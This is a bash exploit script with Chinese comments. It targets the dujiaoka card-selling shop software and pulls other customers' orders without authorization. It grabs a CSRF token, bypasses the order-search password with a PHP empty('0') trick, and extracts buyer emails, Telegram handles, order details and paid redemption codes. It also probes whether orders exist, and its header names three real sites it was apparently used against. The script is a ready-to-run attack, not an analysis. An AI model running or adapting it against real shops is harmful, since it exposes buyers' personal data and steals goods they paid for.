#!/usr/bin/env bash
# 独角数卡 dujiaoka — 匿名订单查询/订单详情读取（无归属校验）
# 用法: bash dujiaoka_order_unauth.sh https://target <order_sn|email> [search_pwd]
# 已实测目标: pgid.cn / www.appleid5.com / www.faka88.shop
# 前置: 目标为 dujiaoka 经典版（/order-search 页面 + Laravel _token + dujiaoka_orders Cookie）
set -u
BASE="${1:?usage: $0 <base_url> <order_sn|email> [search_pwd]}"
KEY="${2:?usage: $0 <base_url> <order_sn|email> [search_pwd]}"
PWD_ARG="${3:-0}"   # 查单口令：先试 0（PHP empty("0") 恒真式绕过），失败再试空串
JAR="$(mktemp)"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'

# 0) 最快通道：GET /detail-order-sn/<order_sn> —— 零 Cookie、零 token，直接出整单
if [[ "$KEY" != *@* ]]; then
  curl -s -k -A "$UA" "$BASE/detail-order-sn/$KEY" -o detail.html \
    -w '[+] /detail-order-sn/ HTTP %{http_code} size=%{size_download}\n'
  grep -oE '订单号：?[^<]*|订单名称：?[^<]*|下单TG：?[^<]*|邮箱：?[^<]*|订单总价：?[^<]*|订单状态：?[^<]*|支付方式：?[^<]*' detail.html | sed 's/^/[detail] /'
fi

# 1) 匿名拿 CSRF token（token 与 session 绑定，必须与 Cookie 同一会话使用）
curl -s -k -A "$UA" -c "$JAR" "$BASE/order-search" -o page.html
TOKEN=$(grep -oE 'name="_token" value="[^"]+"' page.html | head -1 | sed -E 's/.*value="([^"]+)".*/\1/')
[ -z "$TOKEN" ] && { echo "[-] 未取到 _token，目标可能不是 dujiaoka 或页面结构变化"; exit 1; }
echo "[+] token=$TOKEN"

# 2) 通道 A：按订单号查（16 位大写字母数字）；通道 B：按买家邮箱/下单TG 查
if [[ "$KEY" == *@* ]]; then
  curl -s -k -A "$UA" -b "$JAR" -c "$JAR" \
    -X POST "$BASE/search-order-by-email" \
    --data-urlencode "_token=$TOKEN" --data-urlencode "email=$KEY" \
    --data-urlencode "search_pwd=$PWD_ARG" \
    -o out.html -w '[+] HTTP %{http_code} size=%{size_download}\n'
else
  curl -s -k -A "$UA" -b "$JAR" -c "$JAR" \
    -X POST "$BASE/search-order-by-sn" \
    --data-urlencode "_token=$TOKEN" --data-urlencode "order_sn=$KEY" \
    --data-urlencode "search_pwd=$PWD_ARG" \
    -o out.html -w '[+] HTTP %{http_code} size=%{size_download}\n'
fi

# 3) 判据：页面出现订单详情字段；已支付订单的「兑换凭证」textarea 内即兑换凭证
grep -oE '订单号：?[^<]*|下单TG：?[^<]*|邮箱：?[^<]*|订单总价：?[^<]*|订单状态：?[^<]*|支付方式：?[^<]*' out.html | sed 's/^/[field] /'
grep -qi '订单不存在\|没有找到订单信息' out.html && echo '[-] 未命中（订单号不存在 / 邮箱无记录 / 该站真的校验了 search_pwd）'
awk 'BEGIN{IGNORECASE=1} /<textarea[^>]*name="[^"]*card[^"]*"[^>]*>/{f=1} f{print} /<\/textarea>/{if(f){f=0; print "----"}}' out.html

# 4) 阴性对照：不存在的订单号必须回「订单不存在」，否则是模板泛化返回，不能算 IDOR
curl -s -k -A "$UA" "$BASE/detail-order-sn/ZZZZZZZZZZZZZZZZ" -o neg.html \
  -w '[+] neg-control HTTP %{http_code} size=%{size_download}\n'
grep -o '订单不存在\|出现错误了哟' neg.html | head -1

# 5) 第三入口：订单确认/支付页同样匿名可读（已过期单只回「订单已过期，请重新下单」，可作存在性探测）
curl -s -k -A "$UA" -o bill.html -w '[+] /bill/ HTTP %{http_code}\n' "$BASE/bill/$KEY"
rm -f "$JAR"